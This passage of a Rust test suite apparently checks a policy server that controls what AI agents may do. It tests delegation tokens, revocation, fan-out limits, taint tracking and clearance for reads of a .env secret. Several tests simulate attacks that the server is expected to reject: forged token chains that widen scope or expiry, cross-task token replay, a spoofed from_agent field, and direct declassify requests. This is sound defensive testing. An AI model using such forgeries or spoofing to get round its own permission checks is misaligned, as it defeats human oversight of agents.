    let ho2 = pdp_blocking(&client_a, move |c| {
        c.handoff(
            &id_a2,
            "agent-b",
            "group-b",
            "task-ob-2",
            Some(child2),
            None,
        )
    })
    .await
    .expect("A -> B handoff task-ob-2");
    assert_eq!(ho2.decision, DecisionKind::Allow);

    // Without token, B is restricted to intersection of BOTH obligations:
    // `~/proj/other.txt` (allowed by task-ob-1, denied by task-ob-2) -> Deny!
    let b_intersect_deny = client_b
        .decide_async(fs_read_event(
            "agent-b",
            "group-b",
            &client_b.next_request_id("agent-b"),
            "~/proj/other.txt",
            "read_content",
        ))
        .await
        .expect("B obligation intersection deny");
    assert_eq!(b_intersect_deny.decision, DecisionKind::Deny);
    assert_determining_policy(&b_intersect_deny, "delegation_out_of_scope");

    // `~/proj/only_this.txt` (in intersection of both) -> Allow!
    let b_intersect_allow = client_b
        .decide_async(fs_read_event(
            "agent-b",
            "group-b",
            &client_b.next_request_id("agent-b"),
            "~/proj/only_this.txt",
            "read_content",
        ))
        .await
        .expect("B obligation intersection allow");
    assert_eq!(b_intersect_allow.decision, DecisionKind::Allow);

    // Closing both tasks clears B's obligations, restoring ambient direct access.
    pdp_blocking(&admin, |c| c.close_task("task-ob-1"))
        .await
        .expect("close task-ob-1");
    pdp_blocking(&admin, |c| c.close_task("task-ob-2"))
        .await
        .expect("close task-ob-2");
    let b_after_close = client_b
        .decide_async(shell_exec_event(
            "agent-b",
            "group-b",
            &client_b.next_request_id("agent-b"),
            "echo restored",
        ))
        .await
        .expect("B ambient restored after task close");
    assert_eq!(b_after_close.decision, DecisionKind::Allow);
    assert_eq!(b_after_close.delegation_task_id, None);

    drop(admin);
    drop(client_a);
    drop(client_b);
    drop(client_svc);
    shutdown_server(shutdown, handle).await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn e2e_d5_d6_d7_d8_revocation_cycle_fanout_escalation_and_protocol_guards() {
    let auth = AuthConfig {
        admin_token: Some("adm-d5678".to_string()),
        scoped_tokens: vec![
            ScopedToken {
                token: "tok-a".to_string(),
                agent_id: "agent-a".to_string(),
                group_id: "group-a".to_string(),
            },
            ScopedToken {
                token: "tok-b".to_string(),
                agent_id: "agent-b".to_string(),
                group_id: "group-a".to_string(),
            },
            ScopedToken {
                token: "tok-b1".to_string(),
                agent_id: "agent-b1".to_string(),
                group_id: "group-a".to_string(),
            },
            ScopedToken {
                token: "tok-b2".to_string(),
                agent_id: "agent-b2".to_string(),
                group_id: "group-a".to_string(),
            },
            ScopedToken {
                token: "tok-b3".to_string(),
                agent_id: "agent-b3".to_string(),
                group_id: "group-a".to_string(),
            },
            ScopedToken {
                token: "tok-c1".to_string(),
                agent_id: "agent-c1".to_string(),
                group_id: "group-a".to_string(),
            },
            ScopedToken {
                token: "tok-c2".to_string(),
                agent_id: "agent-c2".to_string(),
                group_id: "group-a".to_string(),
            },
        ],
    };
    let (pdp_url, handle, shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
            ..PdpConfig::default()
        },
        SecurityConfig {
            delegation: Some(DelegationConfig::with_key("k1", DELEG_KEY_V1.to_vec())),
            registry: Some(RegistryConfig::default()),
            legacy_sources: Vec::new(),
            runtime_controls: None,
            ifc_enabled: true,
            approval_key: None,
        },
        Some(auth),
    )
    .await;

    let admin = make_pdp_client(&pdp_url, Some("adm-d5678"));
    let client_a = make_pdp_client(&pdp_url, Some("tok-a"));
    let client_b = make_pdp_client(&pdp_url, Some("tok-b"));
    let client_b1 = make_pdp_client(&pdp_url, Some("tok-b1"));
    let client_b2 = make_pdp_client(&pdp_url, Some("tok-b2"));
    let client_b3 = make_pdp_client(&pdp_url, Some("tok-b3"));
    let client_c1 = make_pdp_client(&pdp_url, Some("tok-c1"));
    let client_c2 = make_pdp_client(&pdp_url, Some("tok-c2"));

    // --- D5: Task close revokes root + child tokens and prevents cross-task replay ---
    let root_d5 = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: None,
            task_id: "task-d5".to_string(),
            parent_task_id: None,
            to_agent: "agent-a".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: false,
            clearance: vec![],
        })
    })
    .await
    .expect("issue task-d5 root");
    let child_d5 = DelegationToken::decode(&root_d5.token)
        .unwrap()
        .attenuate(DelegationCaveat {
            to_agent: "agent-b".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/readme.md".to_string()],
            expires_at_ns: root_d5.expires_at_ns,
            redelegate: false,
            cross_group_allowed: false,
        })
        .unwrap()
        .encode()
        .unwrap();

    // Open a second concurrent task BEFORE closing task-d5 so BOTH tasks are open.
    let _open_other = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: None,
            task_id: "task-d5-other".to_string(),
            parent_task_id: None,
            to_agent: "agent-a".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: false,
            clearance: vec![],
        })
    })
    .await
    .expect("issue task-d5-other");

    // While BOTH task-d5 and task-d5-other are open, replaying task-d5's valid token with
    // envelope.task_id = Some("task-d5-other") MUST be rejected immediately with 403 DELEGATION_INVALID!
    let valid_d5 = client_b
        .decide_with_envelope_async(
            fs_read_event(
                "agent-b",
                "group-a",
                &client_b.next_request_id("agent-b"),
                "~/proj/readme.md",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(child_d5.clone()),
                task_id: Some("task-d5".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("D5 valid child token under matching task-d5");
    assert_eq!(valid_d5.decision, DecisionKind::Allow);

    assert_server_error(
        client_b
            .decide_with_envelope_async(
                fs_read_event(
                    "agent-b",
                    "group-a",
                    &client_b.next_request_id("agent-b"),
                    "~/proj/readme.md",
                    "read_content",
                ),
                Some(RequestEnvelope {
                    delegation_permit: Some(child_d5.clone()),
                    task_id: Some("task-d5-other".to_string()),
                    ..Default::default()
                }),
            )
            .await,
        403,
        error_code::DELEGATION_INVALID,
        "cross-task replay while both task-d5 and task-d5-other are open",
    );

    // Non-admin scoped token cannot close task -> 403 FORBIDDEN.
    assert_server_error(
        pdp_blocking(&client_a, |c| c.close_task("task-d5")).await,
        403,
        error_code::FORBIDDEN,
        "D5 non-admin close_task",
    );

    let closed = pdp_blocking(&admin, |c| c.close_task("task-d5"))
        .await
        .expect("admin close task-d5");
    assert!(closed.closed);

    // Old root token -> 403 DELEGATION_REVOKED.
    assert_server_error(
        client_a
            .decide_with_envelope_async(
                fs_read_event(
                    "agent-a",
                    "group-a",
                    &client_a.next_request_id("agent-a"),
                    "~/proj/readme.md",
                    "read_content",
                ),
                Some(RequestEnvelope {
                    delegation_permit: Some(root_d5.token.clone()),
                    task_id: Some("task-d5".to_string()),
                    ..Default::default()
                }),
            )
            .await,
        403,
        error_code::DELEGATION_REVOKED,
        "D5 revoked root token",
    );

    // Closed child token with its own task_id -> 403 DELEGATION_REVOKED; with mismatched task_id -> 403 DELEGATION_INVALID.
    assert_server_error(
        client_b
            .decide_with_envelope_async(
                fs_read_event(
                    "agent-b",
                    "group-a",
                    &client_b.next_request_id("agent-b"),
                    "~/proj/readme.md",
                    "read_content",
                ),
                Some(RequestEnvelope {
                    delegation_permit: Some(child_d5.clone()),
                    task_id: Some("task-d5".to_string()),
                    ..Default::default()
                }),
            )
            .await,
        403,
        error_code::DELEGATION_REVOKED,
        "D5 revoked child token under closed task-d5",
    );
    assert_server_error(
        client_b
            .decide_with_envelope_async(
                fs_read_event(
                    "agent-b",
                    "group-a",
                    &client_b.next_request_id("agent-b"),
                    "~/proj/readme.md",
                    "read_content",
                ),
                Some(RequestEnvelope {
                    delegation_permit: Some(child_d5),
                    task_id: Some("task-d5-other".to_string()),
                    ..Default::default()
                }),
            )
            .await,
        403,
        error_code::DELEGATION_INVALID,
        "D5 cross-task replay of closed token against open task-d5-other",
    );

    // --- D6: Cycle A -> B -> A rejected; max_fanout & max_total -> 429 DELEGATION_FANOUT_EXCEEDED ---
    let root_d6 = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: None,
            task_id: "task-d6-cycle".to_string(),
            parent_task_id: None,
            to_agent: "agent-a".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            max_hops: 4,
            max_fanout: 2,
            max_total: 6,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: false,
            clearance: vec![],
        })
    })
    .await
    .expect("issue task-d6-cycle");
    let hop_ab = DelegationToken::decode(&root_d6.token)
        .unwrap()
        .attenuate(DelegationCaveat {
            to_agent: "agent-b".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            expires_at_ns: root_d6.expires_at_ns,
            redelegate: true,
            cross_group_allowed: false,
        })
        .unwrap();
    let cycle_aba = forge_chain_append(
        &hop_ab,
        DelegationCaveat {
            to_agent: "agent-a".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/readme.md".to_string()],
            expires_at_ns: root_d6.expires_at_ns,
            redelegate: false,
            cross_group_allowed: false,
        },
    )
    .encode()
    .unwrap();
    assert_server_error(
        client_a
            .decide_with_envelope_async(
                fs_read_event(
                    "agent-a",
                    "group-a",
                    &client_a.next_request_id("agent-a"),
                    "~/proj/readme.md",
                    "read_content",
                ),
                Some(RequestEnvelope {
                    delegation_permit: Some(cycle_aba),
                    task_id: Some("task-d6-cycle".to_string()),
                    ..Default::default()
                }),
            )
            .await,
        403,
        error_code::DELEGATION_INVALID,
        "D6 cycle A -> B -> A",
    );

    // max_fanout = 2, max_total = 3:
    let root_fan = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: None,
            task_id: "task-d6-fanout".to_string(),
            parent_task_id: None,
            to_agent: "agent-a".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            max_hops: 3,
            max_fanout: 2,
            max_total: 3,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: false,
            clearance: vec![],
        })
    })
    .await
    .expect("issue task-d6-fanout");
    let tok_fan_a = DelegationToken::decode(&root_fan.token).unwrap();
    let mk_child = |parent: &DelegationToken, to: &str, redeleg: bool| {
        parent
            .attenuate(DelegationCaveat {
                to_agent: to.to_string(),
                to_group: "group-a".to_string(),
                scopes: vec!["fs:read:path=~/proj/readme.md".to_string()],
                expires_at_ns: root_fan.expires_at_ns,
                redelegate: redeleg,
                cross_group_allowed: false,
            })
            .unwrap()
    };
    let tok_b1 = mk_child(&tok_fan_a, "agent-b1", true);
    let tok_b2 = mk_child(&tok_fan_a, "agent-b2", true);
    let tok_b3 = mk_child(&tok_fan_a, "agent-b3", false);

    // Child 1 & Child 2 from parent A succeed (fanout 2/2, total 2/3).
    for (client, agent, tok) in [
        (&client_b1, "agent-b1", tok_b1.encode().unwrap()),
        (&client_b2, "agent-b2", tok_b2.encode().unwrap()),
    ] {
        let resp = client
            .decide_with_envelope_async(
                fs_read_event(
                    agent,
                    "group-a",
                    &client.next_request_id(agent),
                    "~/proj/readme.md",
                    "read_content",
                ),
                Some(RequestEnvelope {
                    delegation_permit: Some(tok),
                    task_id: Some("task-d6-fanout".to_string()),
                    ..Default::default()
                }),
            )
            .await
            .expect("child within fanout");
        assert_eq!(resp.decision, DecisionKind::Allow);
    }

    // Child 3 from same parent A exceeds max_fanout=2 -> 429 DELEGATION_FANOUT_EXCEEDED.
    assert_server_error(
        client_b3
            .decide_with_envelope_async(
                fs_read_event(
                    "agent-b3",
                    "group-a",
                    &client_b3.next_request_id("agent-b3"),
                    "~/proj/readme.md",
                    "read_content",
                ),
                Some(RequestEnvelope {
                    delegation_permit: Some(tok_b3.encode().unwrap()),
                    task_id: Some("task-d6-fanout".to_string()),
                    ..Default::default()
                }),
            )
            .await,
        429,
        error_code::DELEGATION_FANOUT_EXCEEDED,
        "D6 per-parent max_fanout exceeded",
    );

    // B1 -> C1 succeeds (total 3/3), then B2 -> C2 exceeds max_total=3 -> 429 DELEGATION_FANOUT_EXCEEDED.
    let tok_c1 = mk_child(&tok_b1, "agent-c1", false).encode().unwrap();
    let tok_c2 = mk_child(&tok_b2, "agent-c2", false).encode().unwrap();
    let allow_c1 = client_c1
        .decide_with_envelope_async(
            fs_read_event(
                "agent-c1",
                "group-a",
                &client_c1.next_request_id("agent-c1"),
                "~/proj/readme.md",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(tok_c1),
                task_id: Some("task-d6-fanout".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("C1 hits total 3/3");
    assert_eq!(allow_c1.decision, DecisionKind::Allow);

    assert_server_error(
        client_c2
            .decide_with_envelope_async(
                fs_read_event(
                    "agent-c2",
                    "group-a",
                    &client_c2.next_request_id("agent-c2"),
                    "~/proj/readme.md",
                    "read_content",
                ),
                Some(RequestEnvelope {
                    delegation_permit: Some(tok_c2),
                    task_id: Some("task-d6-fanout".to_string()),
                    ..Default::default()
                }),
            )
            .await,
        429,
        error_code::DELEGATION_FANOUT_EXCEEDED,
        "D6 per-task max_total exceeded",
    );

    // --- D7: Offline scope escalation (and expiry widening) with valid HMAC rejected ---
    let root_d7 = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: None,
            task_id: "task-d7-esc".to_string(),
            parent_task_id: None,
            to_agent: "agent-a".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/sub/**".to_string()],
            max_hops: 2,
            max_fanout: 4,
            max_total: 8,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: false,
            clearance: vec![],
        })
    })
    .await
    .expect("issue task-d7-esc");
    let tok_d7_a = DelegationToken::decode(&root_d7.token).unwrap();

    let forged_wider_path = forge_chain_append(
        &tok_d7_a,
        DelegationCaveat {
            to_agent: "agent-b".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            expires_at_ns: root_d7.expires_at_ns,
            redelegate: false,
            cross_group_allowed: false,
        },
    )
    .encode()
    .unwrap();
    let forged_wider_action = forge_chain_append(
        &tok_d7_a,
        DelegationCaveat {
            to_agent: "agent-b".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["shell:exec".to_string()],
            expires_at_ns: root_d7.expires_at_ns,
            redelegate: false,
            cross_group_allowed: false,
        },
    )
    .encode()
    .unwrap();
    let forged_longer_exp = forge_chain_append(
        &tok_d7_a,
        DelegationCaveat {
            to_agent: "agent-b".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/sub/ok.txt".to_string()],
            expires_at_ns: root_d7.expires_at_ns + 1_000_000_000,
            redelegate: false,
            cross_group_allowed: false,
        },
    )
    .encode()
    .unwrap();

    for (label, tok) in [
        ("D7 wider path escalation", forged_wider_path),
        ("D7 wider action escalation", forged_wider_action),
        ("D7 extended expiration", forged_longer_exp),
    ] {
        assert_server_error(
            client_b
                .decide_with_envelope_async(
                    fs_read_event(
                        "agent-b",
                        "group-a",
                        &client_b.next_request_id("agent-b"),
                        "~/proj/sub/ok.txt",
                        "read_content",
                    ),
                    Some(RequestEnvelope {
                        delegation_permit: Some(tok),
                        task_id: Some("task-d7-esc".to_string()),
                        ..Default::default()
                    }),
                )
                .await,
            403,
            error_code::DELEGATION_INVALID,
            label,
        );
    }

    // --- D8: Self-reported context.dbox, direct taint:declassify/endorse, spoofed from_agent ---
    let forged_dbox_event = fs_read_event(
        "agent-a",
        "group-a",
        &client_a.next_request_id("agent-a"),
        "~/proj/readme.md",
        "read_content",
    )
    .into_builder()
    .request_context_field(
        "dbox",
        Value::Object(
            [
                ("conf".to_string(), Value::Array(vec![])),
                ("integ".to_string(), Value::Array(vec![])),
                ("risk".to_string(), Value::Int(0)),
                ("conf_classes".to_string(), Value::Array(vec![])),
            ]
            .into_iter()
            .collect(),
        ),
    )
    .build();
    assert_server_error(
        client_a.decide_async(forged_dbox_event).await,
        400,
        error_code::SELF_REPORTED_CONTEXT_FORBIDDEN,
        "D8 self-reported context.dbox on decide",
    );

    let forged_dbox_rec = build_event(
        &NodeIdentity::new("agent-a", "group-a"),
        ACTION_FS_READ,
        KIND_RESPONSE,
        &client_a.next_request_id("agent-a"),
        &[
            ("path", Value::String("~/proj/readme.md".to_string())),
            (
                "operation",
                entity_value(FS_READ_OPERATION_TYPE, "read_content"),
            ),
        ],
        None,
    )
    .into_builder()
    .request_context_field("dbox", Value::Bool(true))
    .build();
    assert_server_error(
        client_a.record_async(forged_dbox_rec).await,
        400,
        error_code::SELF_REPORTED_CONTEXT_FORBIDDEN,
        "D8 self-reported context.dbox on record",
    );

    for action in [ACTION_TAINT_DECLASSIFY, ACTION_TAINT_ENDORSE] {
        let inputs = [
            ("object_id", Value::String("obj-1".to_string())),
            ("content_sha256", Value::String("deadbeef".to_string())),
            ("requester", Value::String("agent-a".to_string())),
            ("approver", Value::String("admin".to_string())),
            ("reason", Value::String("direct-bypass".to_string())),
        ];
        let req_ev = build_event(
            &NodeIdentity::new("agent-a", "group-a"),
            action,
            KIND_REQUEST,
            &client_a.next_request_id("agent-a"),
            &inputs,
            None,
        );
        assert_server_error(
            client_a.decide_async(req_ev).await,
            403,
            error_code::DECLASSIFY_FORBIDDEN,
            "D8 direct server-managed taint action on decide",
        );
        let rec_ev = build_event(
            &NodeIdentity::new("agent-a", "group-a"),
            action,
            KIND_RESPONSE,
            &client_a.next_request_id("agent-a"),
            &inputs,
            None,
        );
        assert_server_error(
            client_a.record_async(rec_ev).await,
            403,
            error_code::DECLASSIFY_FORBIDDEN,
            "D8 direct server-managed taint action on record",
        );
    }

    for action in [ACTION_AGENT_HANDOFF, ACTION_AGENT_MESSAGE] {
        let spoofed = build_event(
            &NodeIdentity::new("agent-a", "group-a"),
            action,
            KIND_REQUEST,
            &client_a.next_request_id("agent-a"),
            &[
                ("from_agent", Value::String("agent-b".to_string())),
                ("to_agent", Value::String("agent-c1".to_string())),
                ("to_group", Value::String("group-a".to_string())),
                ("task_id", Value::String("task-spoof".to_string())),
            ],
            None,
        );
        assert_server_error(
            client_a.decide_async(spoofed).await,
            403,
            error_code::FORBIDDEN,
            "D8 spoofed from_agent on A2A event",
        );
    }

    drop(admin);
    drop(client_a);
    drop(client_b);
    drop(client_b1);
    drop(client_b2);
    drop(client_b3);
    drop(client_c1);
    drop(client_c2);
    shutdown_server(shutdown, handle).await;
}

// ===========================================================================
// 2. Real-Time Risk Folding, Cross-Group Anti-Laundering & Clearance (D9-D14)
// ===========================================================================

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn e2e_d9_d10_d11_realtime_risk_cross_group_cedar_nt_and_origin_clearance() {
    let policy = format!(
        r#"{DELEGATION_AND_IFC_EXAMPLE}

@id("risk_forbid_probe")
@risk("high")
forbid (principal, action == Box::Action::"fs:read", resource)
when {{ context.input.path == "~/proj/forbidden_probe.txt" }};

@id("forbid_group_a_admin_file")
forbid (principal, action == Box::Action::"fs:read", resource == Box::Resource::"group-a")
when {{ context.input.path == "~/proj/admin_only.txt" }};
"#
    );

    let registry = parse_test_registry(
        r#"
[[resources]]
id = "proj-env"
match = ["fs:~/proj/.env"]
tags = ["secret:env"]

[[resources]]
id = "untrusted-web"
match = ["http:untrusted.example/**"]
tags = ["untrusted:web"]
"#,
    );

    let auth = AuthConfig {
        admin_token: Some("adm-d91011".to_string()),
        scoped_tokens: vec![
            ScopedToken {
                token: "tok-a".to_string(),
                agent_id: "agent-a".to_string(),
                group_id: "group-a".to_string(),
            },
            ScopedToken {
                token: "tok-b".to_string(),
                agent_id: "agent-b".to_string(),
                group_id: "group-b".to_string(),
            },
            ScopedToken {
                token: "tok-a2".to_string(),
                agent_id: "agent-a2".to_string(),
                group_id: "group-a".to_string(),
            },
        ],
    };

    let (pdp_url, handle, shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(policy),
            ..PdpConfig::default()
        },
        ifc_security(
            Some(DelegationConfig::with_key("k1", DELEG_KEY_V1.to_vec())),
            registry,
            None,
        ),
        Some(auth),
    )
    .await;

    let admin = make_pdp_client(&pdp_url, Some("adm-d91011"));
    let client_a = make_pdp_client(&pdp_url, Some("tok-a"));
    let client_a2 = make_pdp_client(&pdp_url, Some("tok-a2"));
    let client_b = make_pdp_client(&pdp_url, Some("tok-b"));

    // --- D10: Cross-group anti-laundering via stateless Cedar_nt ---
    // Confirm agent-b (group-b) CAN directly read `~/proj/admin_only.txt`, whereas agent-a (group-a) cannot.
    let b_direct_admin = client_b
        .decide_async(fs_read_event(
            "agent-b",
            "group-b",
            &client_b.next_request_id("agent-b"),
            "~/proj/admin_only.txt",
            "read_content",
        ))
        .await
        .expect("B direct admin_only read");
    assert_eq!(b_direct_admin.decision, DecisionKind::Allow);

    let a_direct_admin = client_a
        .decide_async(fs_read_event(
            "agent-a",
            "group-a",
            &client_a.next_request_id("agent-a"),
            "~/proj/admin_only.txt",
            "read_content",
        ))
        .await
        .expect("A direct admin_only read");
    assert_eq!(a_direct_admin.decision, DecisionKind::Deny);
    assert_determining_policy(&a_direct_admin, "forbid_group_a_admin_file");

    // Delegate A(group-a) -> B(group-b) with scope covering `~/proj/**`.
    let root_d10 = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: Some("group-b".to_string()),
            task_id: "task-d10".to_string(),
            parent_task_id: None,
            to_agent: "agent-a".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: true,
            clearance: vec!["public".to_string()],
        })
    })
    .await
    .expect("issue task-d10 root");
    let tok_d10_b = DelegationToken::decode(&root_d10.token)
        .unwrap()
        .attenuate(DelegationCaveat {
            to_agent: "agent-b".to_string(),
            to_group: "group-b".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            expires_at_ns: root_d10.expires_at_ns,
            redelegate: false,
            cross_group_allowed: false,
        })
        .unwrap()
        .encode()
        .unwrap();

    // B acting for A can read `~/proj/public.txt` -> Allow.
    let b_for_a_pub = client_b
        .decide_with_envelope_async(
            fs_read_event(
                "agent-b",
                "group-b",
                &client_b.next_request_id("agent-b"),
                "~/proj/public.txt",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(tok_d10_b.clone()),
                task_id: Some("task-d10".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("B for A public read");
    assert_eq!(b_for_a_pub.decision, DecisionKind::Allow);

    // B acting for A tries `~/proj/admin_only.txt` -> Denied by Cedar_nt (cannot launder group-a!).
    let b_for_a_admin = client_b
        .decide_with_envelope_async(
            fs_read_event(
                "agent-b",
                "group-b",
                &client_b.next_request_id("agent-b"),
                "~/proj/admin_only.txt",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(tok_d10_b.clone()),
                task_id: Some("task-d10".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("B for A admin_only read");
    assert_eq!(b_for_a_admin.decision, DecisionKind::Deny);
    assert_determining_policy(&b_for_a_admin, "delegation_enforcement");
    assert!(
        b_for_a_admin
            .errors
            .iter()
            .any(|e| e.contains("upstream delegator 'agent-a'")),
        "expected Cedar_nt upstream denial reason, got {:?}",
        b_for_a_admin.errors
    );

    // --- D11: Read-direction origin clearance prevents reading secret:env for low-clearance origin ---
    // `task-d10` has clearance = ["public"] (no secret:env), so B reading `~/proj/.env` is Denied!
    let b_low_clear = client_b
        .decide_with_envelope_async(
            fs_read_event(
                "agent-b",
                "group-b",
                &client_b.next_request_id("agent-b"),
                "~/proj/.env",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(tok_d10_b.clone()),
                task_id: Some("task-d10".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("D11 low-clearance .env read");
    assert_eq!(b_low_clear.decision, DecisionKind::Deny);
    assert_determining_policy(&b_low_clear, "delegation_enforcement");
    assert!(
        b_low_clear
            .errors
            .iter()
            .any(|e| e.contains("origin clearance")),
        "expected origin clearance denial, got {:?}",
        b_low_clear.errors
    );

    // Contrast: origin cleared for `secret:env:*` allows reading `~/proj/.env`.
    let root_cleared = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-security-admin".to_string(),
            origin_group: None,
            task_id: "task-d11-ok".to_string(),
            parent_task_id: None,
            to_agent: "agent-a".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: true,
            clearance: vec!["secret:env:*".to_string()],
        })
    })
    .await
    .expect("issue cleared root");
    let tok_cleared_b = DelegationToken::decode(&root_cleared.token)
        .unwrap()
        .attenuate(DelegationCaveat {
            to_agent: "agent-b".to_string(),
            to_group: "group-b".to_string(),
            scopes: vec!["fs:read:path=~/proj/.env".to_string()],
            expires_at_ns: root_cleared.expires_at_ns,
            redelegate: false,
            cross_group_allowed: false,
        })
        .unwrap()
        .encode()
        .unwrap();
    let b_high_clear = client_b
        .decide_with_envelope_async(
            fs_read_event(
                "agent-b",
                "group-b",
                &client_b.next_request_id("agent-b"),
                "~/proj/.env",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(tok_cleared_b),
                task_id: Some("task-d11-ok".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("D11 cleared .env read");
    assert_eq!(b_high_clear.decision, DecisionKind::Allow);

    // --- D9 (Part A): Upstream agent-a triggers @risk rule -> B's existing token immediately denied ---
    for i in 0..2 {
        let hit = client_a
            .decide_async(fs_read_event(
                "agent-a",
                "group-a",
                &client_a.next_request_id(&format!("risk-{i}")),
                "~/proj/forbidden_probe.txt",
                "read_content",
            ))
            .await
            .expect("trigger @risk forbid");
        assert_eq!(hit.decision, DecisionKind::Deny);
        assert_determining_policy(&hit, "risk_forbid_probe");
    }
    // B now reuses the exact same `tok_d10_b` that succeeded moments earlier -> immediately Denied!
    let b_after_risk = client_b
        .decide_with_envelope_async(
            fs_read_event(
                "agent-b",
                "group-b",
                &client_b.next_request_id("agent-b"),
                "~/proj/public.txt",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(tok_d10_b),
                task_id: Some("task-d10".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("D9 B after upstream risk");
    assert_eq!(b_after_risk.decision, DecisionKind::Deny);
    assert_determining_policy(&b_after_risk, "delegation_risky_chain");

    // --- D9 (Part B): Upstream agent-a2 acquires untrusted:web in "default" -> B's old token immediately denied ---
    let root_d9b = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-bob".to_string(),
            origin_group: None,
            task_id: "task-d9-integ".to_string(),
            parent_task_id: None,
            to_agent: "agent-a2".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec![
                "fs:read:path=~/proj/**".to_string(),
                "http:request:host=untrusted.example".to_string(),
            ],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: true,
            clearance: vec![],
        })
    })
    .await
    .expect("issue task-d9-integ");
    let tok_d9b_b = DelegationToken::decode(&root_d9b.token)
        .unwrap()
        .attenuate(DelegationCaveat {
            to_agent: "agent-b".to_string(),
            to_group: "group-b".to_string(),
            scopes: vec!["fs:read:path=~/proj/public.txt".to_string()],
            expires_at_ns: root_d9b.expires_at_ns,
            redelegate: false,
            cross_group_allowed: false,
        })
        .unwrap()
        .encode()
        .unwrap();

    let b_before_web = client_b
        .decide_with_envelope_async(
            fs_read_event(
                "agent-b",
                "group-b",
                &client_b.next_request_id("agent-b"),
                "~/proj/public.txt",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(tok_d9b_b.clone()),
                task_id: Some("task-d9-integ".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("B before A2 untrusted read");
    assert_eq!(b_before_web.decision, DecisionKind::Allow);

    // A2 reads untrusted.example in "default" (no envelope) -> acquires untrusted:web across active epoch union.
    let a2_web = client_a2
        .decide_async(http_event(
            "agent-a2",
            "group-a",
            KIND_REQUEST,
            &client_a2.next_request_id("agent-a2"),
            "untrusted.example",
            443,
            "GET",
            "/page",
        ))
        .await
        .expect("A2 untrusted web fetch");
    assert_eq!(a2_web.decision, DecisionKind::Allow);

    // B's previously valid token is immediately denied due to upstream integrity defect.
    let b_after_web = client_b
        .decide_with_envelope_async(
            fs_read_event(
                "agent-b",
                "group-b",
                &client_b.next_request_id("agent-b"),
                "~/proj/public.txt",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(tok_d9b_b),
                task_id: Some("task-d9-integ".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("B after A2 untrusted read");
    assert_eq!(b_after_web.decision, DecisionKind::Deny);
    assert_determining_policy(&b_after_web, "delegation_risky_chain");

    drop(admin);
    drop(client_a);
    drop(client_a2);
